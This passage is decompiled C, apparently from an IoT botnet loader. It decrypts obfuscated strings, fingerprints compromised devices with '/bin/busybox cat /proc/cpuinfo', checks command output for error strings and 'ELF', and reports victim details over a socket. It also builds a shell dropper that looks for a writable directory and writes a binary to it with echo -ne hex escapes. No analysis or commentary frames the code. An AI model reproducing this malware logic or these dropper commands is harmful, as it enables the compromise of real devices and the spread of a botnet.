                                                         (uint)*(byte *)((int)local_168 + iVar29) &
                                                        0xff)) ^ uVar88;
                                      uVar86 = uVar64 & 0xff;
                                      *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^
                                                 ((byte)(uVar64 << 3) | (byte)(uVar86 >> 5));
                                      pbVar91 = pbVar91 + 1;
                                      uVar86 = uVar88;
                                    } while (uVar79 != 0);
                                  }
                                  *(undefined1 *)((int)puVar23 + 0x17e) = 0;
                                }
                                FUN_00061c30(local_1278,puVar23[0x5e]);
                                if (*(char *)((int)puVar23 + 0x17e) == '\0') {
                                  FUN_00039b20(&local_278);
                                  pbVar91 = (byte *)puVar23[0x5e];
                                  uVar79 = (uint)*(ushort *)(puVar23 + 0x5f);
                                  FUN_00036ff0(local_168,&local_278,0x100);
                                  if (uVar79 != 0) {
                                    iVar28 = 0;
                                    uVar88 = 0;
                                    iVar29 = 0;
                                    uVar86 = 1;
                                    do {
                                      uVar64 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                                      iVar28 = (iVar28 + 1) % 0x100;
                                      bVar42 = *(byte *)((int)local_168 + iVar28);
                                      uVar88 = bVar42 + uVar88;
                                      sVar1 = (short)iVar28 + ((ushort)uVar88 & 0xff);
                                      iVar30 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf)
                                                                              >> 7 & 0xff) & 0xff00)
                                                           );
                                      bVar62 = *(byte *)((int)local_168 + iVar30);
                                      *(undefined1 *)((int)local_168 + iVar28) =
                                           *(undefined1 *)((int)local_168 + (uVar88 & 0xff));
                                      iVar29 = (uint)bVar62 + iVar29;
                                      *(byte *)((int)local_168 + (uVar88 & 0xff)) = bVar42;
                                      if (-1 < (int)uVar86) {
                                        uVar64 = uVar86 >> 0x1f | uVar86 << 1;
                                      }
                                      uVar79 = uVar79 - 1;
                                      uVar75 = *(byte *)((int)local_168 +
                                                        ((uint)*(byte *)((int)local_168 +
                                                                        (iVar29 + uVar88 & 0xff)) +
                                                         (uint)*(byte *)((int)local_168 + iVar30) &
                                                        0xff)) ^ uVar64;
                                      uVar86 = uVar75 & 0xff;
                                      *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^
                                                 ((byte)(uVar75 << 3) | (byte)(uVar86 >> 5));
                                      pbVar91 = pbVar91 + 1;
                                      uVar86 = uVar64;
                                    } while (uVar79 != 0);
                                  }
                                  *(undefined1 *)((int)puVar23 + 0x17e) = 1;
                                }
                              }
                              uVar79 = *puVar43;
                              uVar58 = FUN_000621e4(local_1278);
                              FUN_0005dc50(uVar79,local_1278,uVar58);
                              FUN_0005dc50(*puVar43,"\r\n",2);
                              iVar27 = iVar27 + 1;
                            } while (iVar27 != 0xc);
                            uVar79 = 7;
                          }
                          *puVar69 = uVar79;
                        }
                        goto LAB_0004bf50;
                      case 7:
                        puVar83 = (ushort *)(DAT_0008723c + 0x5f);
                        if (*(char *)((int)DAT_0008723c + 0x186) != '\0') {
                          FUN_00039b20(local_1278);
                          uVar86 = (uint)*(ushort *)(puVar23 + 0x61);
                          pbVar91 = (byte *)puVar23[0x60];
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          if (uVar86 != 0) {
                            iVar27 = 0;
                            uVar88 = 0;
                            iVar28 = 0;
                            uVar79 = 1;
                            do {
                              uVar64 = (uVar79 >> 0x1f | uVar79 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar79) {
                                uVar64 = uVar79 >> 0x1f | uVar79 << 1;
                              }
                              uVar86 = uVar86 - 1;
                              iVar27 = (iVar27 + 1) % 0x100;
                              bVar42 = *(byte *)((int)&local_278 + iVar27);
                              uVar88 = bVar42 + uVar88;
                              sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                              iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              bVar62 = *(byte *)((int)&local_278 + iVar29);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                              iVar28 = (uint)bVar62 + iVar28;
                              *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                              uVar75 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (iVar28 + uVar88 & 0xff)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar29) & 0xff))
                                       ^ uVar64;
                              uVar79 = uVar75 & 0xff;
                              local_19a4 = (uint *)((uint)*pbVar91 ^ uVar79 >> 4);
                              *pbVar91 = (byte)local_19a4 ^
                                         ((byte)(uVar75 << 3) | (byte)(uVar79 >> 5));
                              pbVar91 = pbVar91 + 1;
                              uVar79 = uVar64;
                            } while (uVar86 != 0);
                            uVar79 = *puVar56;
                          }
                          *(undefined1 *)((int)puVar23 + 0x186) = 0;
                        }
                        pbVar91 = (byte *)puVar23[0x60];
                        uVar86 = FUN_000621e4(pbVar91);
                        if (uVar86 <= uVar79) {
                          uVar88 = 0;
                          iVar27 = iVar25;
                          do {
                            uVar64 = 0;
                            if (uVar86 != 0) {
                              while( true ) {
                                puVar81 = (uint *)(uint)pbVar91[uVar64];
                                if (puVar81 != (uint *)0x3f) {
                                  local_19a4 = (uint *)(uint)*(byte *)(iVar27 + uVar64);
                                }
                                if (puVar81 != (uint *)0x3f && local_19a4 != puVar81) break;
                                uVar64 = uVar64 + 1;
                                if (uVar86 == uVar64) goto LAB_0004e7dc;
                              }
                            }
                            if (uVar64 == uVar86) {
LAB_0004e7dc:
                              local_19a4 = (uint *)(uVar88 + uVar86);
                              goto LAB_0004e7e0;
                            }
                            uVar88 = uVar88 + 1;
                            iVar27 = iVar27 + 1;
                          } while (uVar88 <= uVar79 - uVar86);
                        }
                        local_19a4 = (uint *)0xffffffff;
LAB_0004e7e0:
                        FUN_00039b20(local_1278);
                        uVar79 = (uint)*(ushort *)(puVar23 + 0x61);
                        FUN_00036ff0(&local_278,local_1278,0x100);
                        if (uVar79 != 0) {
                          iVar27 = 0;
                          uVar88 = 0;
                          iVar28 = 0;
                          uVar86 = 1;
                          do {
                            iVar27 = (iVar27 + 1) % 0x100;
                            bVar42 = *(byte *)((int)&local_278 + iVar27);
                            uVar88 = bVar42 + uVar88;
                            sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                            iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                   0xff) & 0xff00));
                            bVar62 = *(byte *)((int)&local_278 + iVar29);
                            *(undefined1 *)((int)&local_278 + iVar27) =
                                 *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                            iVar28 = (uint)bVar62 + iVar28;
                            *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                            uVar64 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                            if (-1 < (int)uVar86) {
                              uVar64 = uVar86 >> 0x1f | uVar86 << 1;
                            }
                            uVar79 = uVar79 - 1;
                            uVar75 = *(byte *)((int)&local_278 +
                                              ((uint)*(byte *)((int)&local_278 +
                                                              (iVar28 + uVar88 & 0xff)) +
                                               (uint)*(byte *)((int)&local_278 + iVar29) & 0xff)) ^
                                     uVar64;
                            uVar86 = uVar75 & 0xff;
                            *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^
                                       ((byte)(uVar75 << 3) | (byte)(uVar86 >> 5));
                            pbVar91 = pbVar91 + 1;
                            uVar86 = uVar64;
                          } while (uVar79 != 0);
                        }
                        puVar77 = (uint *)((int)local_19a4 + 1);
                        if ((uint *)((int)local_19a4 + 1) != (uint *)0x0) {
                          puVar77 = local_19a4;
                        }
                        *(undefined1 *)((int)puVar23 + 0x186) = 1;
                        if ((int)puVar77 < 1) goto LAB_0004bf50;
                        *puVar69 = 10;
                        if ((ushort)*puVar44 == 0x28) {
                          FUN_0005dc50(*puVar43,
                                       "/bin/busybox cat /proc/cpuinfo || cat /proc/cpuinfo",0x33);
                          FUN_0005dc50(*puVar43,"\r\n",2);
                          *puVar69 = 9;
                        }
                        else {
                          if (*(char *)((int)puVar23 + 0x17e) != '\0') {
                            FUN_00039b20(local_1278);
                            pbVar91 = (byte *)puVar23[0x5e];
                            uVar79 = (uint)*puVar83;
                            FUN_00036ff0(&local_278,local_1278,0x100);
                            if (uVar79 != 0) {
                              iVar27 = 0;
                              uVar88 = 0;
                              iVar28 = 0;
                              uVar86 = 1;
                              do {
                                uVar64 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                                iVar27 = (iVar27 + 1) % 0x100;
                                bVar42 = *(byte *)((int)&local_278 + iVar27);
                                uVar88 = bVar42 + uVar88;
                                sVar1 = (short)iVar27 + ((ushort)uVar88 & 0xff);
                                iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                bVar62 = *(byte *)((int)&local_278 + iVar29);
                                *(undefined1 *)((int)&local_278 + iVar27) =
                                     *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                                iVar28 = (uint)bVar62 + iVar28;
                                *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                                if (-1 < (int)uVar86) {
                                  uVar64 = uVar86 >> 0x1f | uVar86 << 1;
                                }
                                uVar79 = uVar79 - 1;
                                uVar75 = *(byte *)((int)&local_278 +
                                                  ((uint)*(byte *)((int)&local_278 +
                                                                  (iVar28 + uVar88 & 0xff)) +
                                                   (uint)*(byte *)((int)&local_278 + iVar29) & 0xff)
                                                  ) ^ uVar64;
                                uVar86 = uVar75 & 0xff;
                                *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^
                                           ((byte)(uVar75 << 3) | (byte)(uVar86 >> 5));
                                pbVar91 = pbVar91 + 1;
                                uVar86 = uVar64;
                              } while (uVar79 != 0);
                            }
                            *(undefined1 *)((int)puVar23 + 0x17e) = 0;
                          }
                          uVar73 = puVar23[0x5e];
                          uVar79 = *puVar43;
                          uVar58 = FUN_000621e4(uVar73);
                          FUN_0005dc50(uVar79,uVar73,uVar58);
                          FUN_0005dc50(*puVar43,"\r\n",2);
                          puVar23 = DAT_0008723c;
                          if (*(char *)((int)DAT_0008723c + 0x17e) == '\0') {
                            FUN_00039b20(local_1278);
                            pbVar91 = (byte *)puVar23[0x5e];
                            uVar79 = (uint)*(ushort *)(puVar23 + 0x5f);
                            FUN_00036ff0(&local_278,local_1278,0x100);
                            if (uVar79 != 0) {
                              iVar27 = 0;
                              bVar42 = 0;
                              cVar61 = '\0';
                              uVar86 = 1;
                              do {
                                iVar27 = (iVar27 + 1) % 0x100;
                                cVar3 = *(char *)((int)&local_278 + iVar27);
                                bVar42 = cVar3 + bVar42;
                                sVar1 = (short)iVar27 + (ushort)bVar42;
                                iVar28 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                cVar2 = *(char *)((int)&local_278 + iVar28);
                                *(undefined1 *)((int)&local_278 + iVar27) =
                                     *(undefined1 *)((int)&local_278 + (uint)bVar42);
                                cVar61 = cVar2 + cVar61;
                                *(char *)((int)&local_278 + (uint)bVar42) = cVar3;
                                uVar88 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                                if (-1 < (int)uVar86) {
                                  uVar88 = uVar86 >> 0x1f | uVar86 << 1;
                                }
                                uVar79 = uVar79 - 1;
                                uVar64 = *(byte *)((int)&local_278 +
                                                  ((uint)*(byte *)((int)&local_278 +
                                                                  (uint)(byte)(cVar61 + bVar42)) +
                                                   (uint)*(byte *)((int)&local_278 + iVar28) & 0xff)
                                                  ) ^ uVar88;
                                uVar86 = uVar64 & 0xff;
                                *pbVar91 = *pbVar91 ^ (byte)(uVar86 >> 4) ^
                                           ((byte)(uVar64 << 3) | (byte)(uVar86 >> 5));
                                pbVar91 = pbVar91 + 1;
                                uVar86 = uVar88;
                              } while (uVar79 != 0);
                            }
                            *(undefined1 *)((int)puVar23 + 0x17e) = 1;
                          }
                        }
                        break;
                      case 8:
                        if (0x17 < uVar79) {
                          uVar86 = 0;
                          do {
                            iVar27 = iVar26 + uVar86;
                            if (*(char *)(iVar27 + 0x1c) == 'o') {
                              cVar61 = *(char *)(iVar27 + 0x1d);
                              bVar95 = cVar61 == ' ';
                              if (bVar95) {
                                cVar61 = *(char *)(iVar27 + 0x1e);
                              }
                              if (bVar95 && cVar61 == 's') {
                                cVar61 = *(char *)(iVar27 + 0x1f);
                                bVar95 = cVar61 == 'u';
                                if (bVar95) {
                                  cVar61 = *(char *)(iVar27 + 0x20);
                                }
                                if (bVar95 && cVar61 == 'c') {
                                  cVar61 = *(char *)(iVar27 + 0x21);
                                  bVar95 = cVar61 == 'h';
                                  if (bVar95) {
                                    cVar61 = *(char *)(iVar27 + 0x22);
                                  }
                                  if (bVar95 && cVar61 == ' ') {
                                    cVar61 = *(char *)(iVar27 + 0x23);
                                    bVar95 = cVar61 == 'f';
                                    if (bVar95) {
                                      cVar61 = *(char *)(iVar27 + 0x24);
                                    }
                                    if (bVar95 && cVar61 == 'i') {
                                      cVar61 = *(char *)(iVar27 + 0x25);
                                      bVar95 = cVar61 == 'l';
                                      if (bVar95) {
                                        cVar61 = *(char *)(iVar27 + 0x26);
                                      }
                                      if (bVar95 && cVar61 == 'e') {
                                        cVar61 = *(char *)(iVar27 + 0x27);
                                        bVar95 = cVar61 == ' ';
                                        if (bVar95) {
                                          cVar61 = *(char *)(iVar27 + 0x28);
                                        }
                                        if (bVar95 && cVar61 == 'o') {
                                          cVar61 = *(char *)(iVar27 + 0x29);
                                          bVar95 = cVar61 == 'r';
                                          if (bVar95) {
                                            cVar61 = *(char *)(iVar27 + 0x2a);
                                          }
                                          if (bVar95 && cVar61 == ' ') {
                                            cVar61 = *(char *)(iVar27 + 0x2b);
                                            bVar95 = cVar61 == 'd';
                                            if (bVar95) {
                                              cVar61 = *(char *)(iVar27 + 0x2c);
                                            }
                                            if (bVar95 && cVar61 == 'i') {
                                              cVar61 = *(char *)(iVar27 + 0x2d);
                                              bVar95 = cVar61 == 'r';
                                              if (bVar95) {
                                                cVar61 = *(char *)(iVar27 + 0x2e);
                                              }
                                              if (bVar95 && cVar61 == 'e') {
                                                cVar61 = *(char *)(iVar27 + 0x2f);
                                                bVar95 = cVar61 == 'c';
                                                if (bVar95) {
                                                  cVar61 = *(char *)(iVar27 + 0x30);
                                                }
                                                if (bVar95 && cVar61 == 't') {
                                                  cVar61 = *(char *)(iVar27 + 0x31);
                                                  bVar95 = cVar61 == 'o';
                                                  if (bVar95) {
                                                    cVar61 = *(char *)(iVar27 + 0x32);
                                                  }
                                                  if ((bVar95 && cVar61 == 'r') &&
                                                     (*(char *)(iVar27 + 0x33) == 'y')) {
                                                    if (uVar86 != 0xffffffe7) goto LAB_0004e300;
                                                    break;
                                                  }
                                                }
                                              }
                                            }
                                          }
                                        }
                                      }
                                    }
                                  }
                                }
                              }
                            }
                            uVar86 = uVar86 + 1;
                          } while (uVar86 <= uVar79 - 0x18);
                        }
                        if (0x10 < uVar79) {
                          uVar86 = 0;
                          do {
                            iVar27 = iVar26 + uVar86;
                            cVar61 = *(char *)(iVar27 + 0x1c);
                            bVar95 = cVar61 == 'c';
                            if (bVar95) {
                              cVar61 = *(char *)(iVar27 + 0x1d);
                            }
                            if (bVar95 && cVar61 == 'o') {
                              cVar61 = *(char *)(iVar27 + 0x1e);
                              bVar95 = cVar61 == 'm';
                              if (bVar95) {
                                cVar61 = *(char *)(iVar27 + 0x1f);
                              }
                              if (bVar95 && cVar61 == 'm') {
                                cVar61 = *(char *)(iVar27 + 0x20);
                                bVar95 = cVar61 == 'a';
                                if (bVar95) {
                                  cVar61 = *(char *)(iVar27 + 0x21);
                                }
                                if (bVar95 && cVar61 == 'n') {
                                  cVar61 = *(char *)(iVar27 + 0x22);
                                  bVar95 = cVar61 == 'd';
                                  if (bVar95) {
                                    cVar61 = *(char *)(iVar27 + 0x23);
                                  }
                                  if (bVar95 && cVar61 == ' ') {
                                    cVar61 = *(char *)(iVar27 + 0x24);
                                    bVar95 = cVar61 == 'n';
                                    if (bVar95) {
                                      cVar61 = *(char *)(iVar27 + 0x25);
                                    }
                                    if (bVar95 && cVar61 == 'o') {
                                      cVar61 = *(char *)(iVar27 + 0x26);
                                      bVar95 = cVar61 == 't';
                                      if (bVar95) {
                                        cVar61 = *(char *)(iVar27 + 0x27);
                                      }
                                      if (bVar95 && cVar61 == ' ') {
                                        cVar61 = *(char *)(iVar27 + 0x28);
                                        bVar95 = cVar61 == 'f';
                                        if (bVar95) {
                                          cVar61 = *(char *)(iVar27 + 0x29);
                                        }
                                        if (bVar95 && cVar61 == 'o') {
                                          cVar61 = *(char *)(iVar27 + 0x2a);
                                          bVar95 = cVar61 == 'u';
                                          if (bVar95) {
                                            cVar61 = *(char *)(iVar27 + 0x2b);
                                          }
                                          if ((bVar95 && cVar61 == 'n') &&
                                             (*(char *)(iVar27 + 0x2c) == 'd')) {
                                            if (uVar86 != 0xffffffee) goto LAB_0004e300;
                                            break;
                                          }
                                        }
                                      }
                                    }
                                  }
                                }
                              }
                            }
                            uVar86 = uVar86 + 1;
                          } while (uVar86 <= uVar79 - 0x11);
                        }
                        if (uVar79 < 3) goto LAB_00050fc8;
                        uVar86 = 0;
                        while( true ) {
                          iVar27 = iVar26 + uVar86;
                          cVar61 = *(char *)(iVar27 + 0x1c);
                          bVar95 = cVar61 == 'E';
                          if (bVar95) {
                            cVar61 = *(char *)(iVar27 + 0x1d);
                          }
                          if ((bVar95 && cVar61 == 'L') && (*(char *)(iVar27 + 0x1e) == 'F')) break;
                          uVar86 = uVar86 + 1;
                          if (uVar79 - 3 < uVar86) goto LAB_00050fc8;
                        }
                        local_19a4 = (uint *)(uVar86 + 3);
                        puVar81 = local_19a4;
                        if (uVar86 == 0xfffffffc) goto LAB_00050fc8;
                        uVar63 = *(ushort *)((int)puVar68 + uVar86 + 0x2d);
                        *(ushort *)puVar44 = uVar63;
                        cVar61 = *(char *)((int)puVar68 + uVar86 + 0x20);
                        *(char *)((int)puVar68 + 0x41e) = cVar61;
                        cVar3 = *(char *)((int)puVar68 + uVar86 + 0x21);
                        if (cVar61 == '\x02') {
                          uVar63 = uVar63 << 8 | uVar63 >> 8;
                          *(ushort *)puVar44 = uVar63;
                        }
                        *(char *)((int)puVar68 + 0x41f) = cVar3;
                        if (((uVar63 == 0) || (uVar63 == 3 || cVar61 == '\0')) || (cVar3 == '\0')) {
                          if (-1 < (int)*puVar43) {
                            FUN_00063784();
                          }
                          if (*puVar48 != 0) {
                            thunk_FUN_0005b784();
                            *puVar48 = 0;
                            *puVar47 = 0;
                            *puVar46 = 0;
                          }
                          if (*puVar49 != 0) {
                            thunk_FUN_0005b784();
                            *puVar49 = 0;
                            *(byte *)puVar45 = 0;
                          }
                          local_19a4 = (uint *)0xffffffff;
                          *puVar43 = 0xffffffff;
                          *puVar69 = 0;
                        }
                        else {
                          if (-1 < (int)*puVar43) {
                            FUN_00063784();
                          }
                          if (*puVar48 != 0) {
                            thunk_FUN_0005b784();
                            *puVar48 = 0;
                            *puVar47 = 0;
                            *puVar46 = 0;
                          }
                          *puVar43 = 0xffffffff;
                          *puVar69 = 0;
                          uStack_126f = 0;
                          cStack_1270 = '\0';
                          local_126c = 0;
                          if (*puVar43 != 0xffffffff) {
                            FUN_00063784();
                          }
                          uVar79 = FUN_0005ddb4(2,1,0);
                          *puVar43 = uVar79;
                          if (uVar79 != 0xffffffff) {
                            FUN_00061b28(puVar56,0,0x404);
                            *puVar48 = uVar24;
                            puVar68[0x10a] = uVar65;
                            puVar68[0x10d] = uVar71;
                            puVar68[0x10e] = uVar92;
                            puVar68[0x10d] = 0;
                            uVar86 = FUN_0005b224(uVar79,3,0);
                            FUN_0005b224(uVar79,4,uVar86 | 0x800);
                            *puVar69 = 1;
                            uVar79 = *puVar43;
                            local_1278._2_2_ = (undefined2)*puVar53;
                            *puVar54 = DAT_000872a8;
                            uStack_1274 = *puVar52;
                            local_1278[0] = '\x02';
                            local_1278[1] = '\0';
                            FUN_0005da54(uVar79,local_1278);
                            puVar81 = puVar54;
                          }
                          piVar80 = (int *)thunk_FUN_0005c234(0xc);
                          if (piVar80 != (int *)0x0) {
                            uVar79 = *puVar52;
                            *piVar80 = 0;
                            piVar80[1] = 0;
                            piVar80[2] = 0;
                            puVar37 = (undefined1 *)thunk_FUN_0005c234(4);
                            if (puVar37 == (undefined1 *)0x0) {
                              uVar18 = FUN_0005dbe8((short)*puVar53);
                              iVar27 = 0;
                              iVar28 = 2;
                              puVar38 = (undefined1 *)FUN_0005d0b8(0,2);
                            }
                            else {
                              uVar58 = FUN_0005dbe0(uVar79);
                              *piVar80 = (int)puVar37;
                              puVar37[2] = (char)((uint)uVar58 >> 8);
                              puVar37[3] = (char)uVar58;
                              *puVar37 = (char)((uint)uVar58 >> 0x18);
                              iVar27 = 4;
                              puVar37[1] = (char)((uint)uVar58 >> 0x10);
                              uVar79 = *puVar53;
                              piVar80[2] = 4;
                              uVar18 = FUN_0005dbe8((short)uVar79);
                              iVar28 = 6;
                              puVar38 = (undefined1 *)FUN_0005d0b8(puVar37,6);
                            }
                            if (puVar38 != (undefined1 *)0x0) {
                              *piVar80 = (int)puVar38;
                              puVar38[iVar27] = (char)((ushort)uVar18 >> 8);
                              (puVar38 + iVar27)[1] = (char)uVar18;
                              piVar80[2] = iVar28;
                              iVar27 = iVar28;
                              puVar37 = puVar38;
                            }
                            uVar58 = *(undefined4 *)*puVar51;
                            iVar30 = FUN_000621e4(uVar58);
                            iVar29 = iVar27 + 4;
                            iVar28 = FUN_0005d0b8(puVar37,iVar29);
                            if (iVar28 == 0) {
                              iVar28 = *piVar80;
                              iVar29 = piVar80[2];
                            }
                            else {
                              *piVar80 = iVar28;
                              puVar37 = (undefined1 *)(iVar28 + iVar27);
                              *puVar37 = (char)((uint)iVar30 >> 0x18);
                              puVar37[2] = (char)((uint)iVar30 >> 8);
                              puVar37[3] = (char)iVar30;
                              puVar37[1] = (char)((uint)iVar30 >> 0x10);
                              piVar80[2] = iVar29;
                            }
                            if (iVar30 != 0) {
                              iVar31 = iVar29 + iVar30;
                              iVar27 = FUN_0005d0b8(iVar28,iVar31);
                              if (iVar27 != 0) {
                                *piVar80 = iVar27;
                                FUN_00036ff0(iVar27 + iVar29,uVar58,iVar30);
                                piVar80[2] = iVar31;
                                iVar29 = iVar31;
                                iVar28 = iVar27;
                              }
                            }
                            uVar58 = *(undefined4 *)(*puVar51 + 4);
                            iVar27 = FUN_000621e4(uVar58);
                            iVar31 = iVar29 + 4;
                            iVar30 = FUN_0005d0b8(iVar28,iVar31);
                            if (iVar30 != 0) {
                              *piVar80 = iVar30;
                              puVar37 = (undefined1 *)(iVar30 + iVar29);
                              *puVar37 = (char)((uint)iVar27 >> 0x18);
                              puVar37[2] = (char)((uint)iVar27 >> 8);
                              puVar37[3] = (char)iVar27;
                              puVar37[1] = (char)((uint)iVar27 >> 0x10);
                              piVar80[2] = iVar31;
                              iVar29 = iVar31;
                              iVar28 = iVar30;
                            }
                            if (iVar27 != 0) {
                              iVar30 = iVar29 + iVar27;
                              iVar28 = FUN_0005d0b8(iVar28,iVar30);
                              if (iVar28 == 0) {
                                iVar28 = *piVar80;
                                iVar29 = piVar80[2];
                              }
                              else {
                                *piVar80 = iVar28;
                                FUN_00036ff0(iVar28 + iVar29,uVar58,iVar27);
                                piVar80[2] = iVar30;
                                iVar29 = iVar30;
                              }
                            }
                            puVar81 = (uint *)(iVar29 + 1);
                            iVar27 = FUN_0005d0b8(iVar28,puVar81);
                            if (iVar27 == 0) {
                              puVar81 = (uint *)piVar80[2];
                            }
                            else {
                              *piVar80 = iVar27;
                              *(undefined1 *)(iVar27 + iVar29) = 0;
                              piVar80[2] = (int)puVar81;
                            }
                          }
                          local_1278[0] = 'e';
                          local_1278._2_2_ = SUB42(puVar81,0);
                          FUN_00063ae8(DAT_000872dc,local_1278,4);
                          FUN_00063ae8(DAT_000872dc,*piVar80,puVar81);
                          thunk_FUN_0005b784(piVar80[1]);
                          thunk_FUN_0005b784(piVar80);
                          puVar77 = local_19a4;
                          if ((int)local_19a4 < 1) goto LAB_0004bf50;
                          *(undefined1 *)((int)puVar68 + 0x439) = 0;
                          uVar79 = *puVar43;
                          *(undefined1 *)(*puVar49 + 0x198) = 1;
                          if (-1 < (int)uVar79) {
                            FUN_00063784();
                          }
                          if (*puVar48 != 0) {
                            thunk_FUN_0005b784();
                            *puVar48 = 0;
                            *puVar47 = 0;
                            *puVar46 = 0;
                          }
                          *puVar43 = 0xffffffff;
                          *puVar69 = 0;
                          uStack_126f = 0;
                          cStack_1270 = '\0';
                          local_126c = 0;
                          if (*puVar43 != 0xffffffff) {
                            FUN_00063784();
                          }
                          uVar79 = FUN_0005ddb4(2,1,0);
                          *puVar43 = uVar79;
                          if (uVar79 != 0xffffffff) {
                            FUN_00061b28(puVar56,0,0x404);
                            *puVar48 = uVar24;
                            puVar68[0x10a] = uVar65;
                            puVar68[0x10d] = uVar71;
                            puVar68[0x10e] = uVar92;
                            puVar68[0x10d] = 0;
                            uVar86 = FUN_0005b224(uVar79,3,0);
                            FUN_0005b224(uVar79,4,uVar86 | 0x800);
                            *puVar69 = 1;
                            uVar79 = *puVar43;
                            local_1278._2_2_ = (undefined2)*puVar53;
                            *puVar54 = DAT_000872a8;
                            uStack_1274 = *puVar52;
                            local_1278[0] = '\x02';
                            local_1278[1] = '\0';
                            FUN_0005da54(uVar79,local_1278);
                          }
                        }
                        break;
                      case 9:
                        if (7 < uVar79) {
                          uVar86 = 0;
                          do {
                            iVar27 = iVar26 + uVar86;
                            if (*(char *)(iVar27 + 0x1c) == 'r') {
                              cVar61 = *(char *)(iVar27 + 0x1d);
                              bVar95 = cVar61 == 'o';
                              if (bVar95) {
                                cVar61 = *(char *)(iVar27 + 0x1e);
                              }
                              if (bVar95 && cVar61 == 'c') {
                                cVar61 = *(char *)(iVar27 + 0x1f);
                                bVar95 = cVar61 == 'e';
                                if (bVar95) {
                                  cVar61 = *(char *)(iVar27 + 0x20);
                                }
                                if (bVar95 && cVar61 == 's') {
                                  cVar61 = *(char *)(iVar27 + 0x21);
                                  bVar95 = cVar61 == 's';
                                  if (bVar95) {
                                    cVar61 = *(char *)(iVar27 + 0x22);
                                  }
                                  if ((bVar95 && cVar61 == 'o') && (*(char *)(iVar27 + 0x23) == 'r')
                                     ) {
                                    local_19a4 = (uint *)(uVar86 + 8);
                                    if (uVar86 != 0xfffffff7) goto LAB_0004c87c;
                                    break;
                                  }
                                }
                              }
                            }
                            uVar86 = uVar86 + 1;
                          } while (uVar86 <= uVar79 - 8);
                        }
                        puVar81 = local_19a4;
                        if (4 < uVar79) {
                          uVar86 = 0;
                          do {
                            iVar27 = iVar26 + uVar86;
                            cVar61 = *(char *)(iVar27 + 0x1c);
                            bVar95 = cVar61 == 'm';
                            if (bVar95) {
                              cVar61 = *(char *)(iVar27 + 0x1d);
                            }
                            if (bVar95 && cVar61 == 'o') {
                              cVar61 = *(char *)(iVar27 + 0x1e);
                              bVar95 = cVar61 == 'd';
                              if (bVar95) {
                                cVar61 = *(char *)(iVar27 + 0x1f);
                              }
                              if ((bVar95 && cVar61 == 'e') && (*(char *)(iVar27 + 0x20) == 'l'))
                              goto code_r0x0004c870;
                            }
                            uVar86 = uVar86 + 1;
                            if (uVar79 - 5 < uVar86) break;
                          } while( true );
                        }
                        goto LAB_00050fc8;
                      case 10:
                        local_19ac = (uint *)0x0;
                        if (*puVar47 != 0) {
LAB_0004d1b4:
                          iVar27 = 1;
                          do {
                            if ((puVar68[0x10c] != 0) && (uVar79 = puVar68[0x10d], 0 < (int)uVar79))
                            {
                              uVar79 = uVar79 + 0xff;
                              uVar86 = *puVar47;
                              if ((int)uVar86 < (int)(uVar79 >> 8)) {
                                uVar79 = uVar79 >> 8;
                                iVar28 = 0;
                                do {
                                  if ((int)uVar79 <= (int)uVar86) break;
                                  iVar30 = puVar68[0x10d] + uVar86 * -0x100;
                                  iVar29 = 0x100;
                                  if (iVar30 < 0x100) {
                                    iVar29 = iVar30;
                                  }
                                  if (uVar86 == 0) {
                                    FUN_00036ff0(local_1278,
                                                 "for d in /var /var/tmp /dev /dev/shm /data /etc /mnt /tmp; do [ -w \"$d\" ] && cd \"$d\" && break; done; cp /bin/echo .f 2>/dev/null; echo -ne \'"
                                                 ,0x8d);
                                    iVar31 = 0x8c;
                                  }
                                  else {
                                    iVar31 = 10;
                                    cStack_1270 = ' ';
                                    uStack_126f = 0x27;
                                    local_1278[0] = (char)uVar6;
                                    local_1278[1] = SUB81(uVar6,1);
                                    local_1278._2_2_ = SUB82(uVar6,2);
                                    uStack_1274 = SUB84(uVar6,4);
                                  }
                                  if (0 < iVar30) {
                                    if (iVar29 < 2) {
                                      iVar29 = 1;
                                    }
                                    iVar30 = 0;
                                    pbVar91 = (byte *)(puVar68[0x10c] + uVar86 * 0x100);
                                    do {
                                      cVar61 = "0123456789abcdef"[*pbVar91 >> 4];
                                      cVar3 = "0123456789abcdef"[*pbVar91 & 0xf];
                                      puVar22 = (undefined2 *)(local_1278 + iVar30 + iVar31);
                                      *puVar22 = 0x785c;
                                      iVar30 = iVar30 + 4;
                                      *(char *)((int)puVar22 + 3) = cVar3;
                                      *(char *)(puVar22 + 1) = cVar61;
                                      pbVar91 = pbVar91 + 1;
                                    } while (iVar29 * 4 != iVar30);
                                    iVar31 = iVar31 + iVar30;
                                  }
                                  *(undefined2 *)(local_1278 + iVar31) = 0x2027;
                                  local_1278[iVar31 + 2] = 0x3e;
                                  iVar29 = iVar31 + 3;
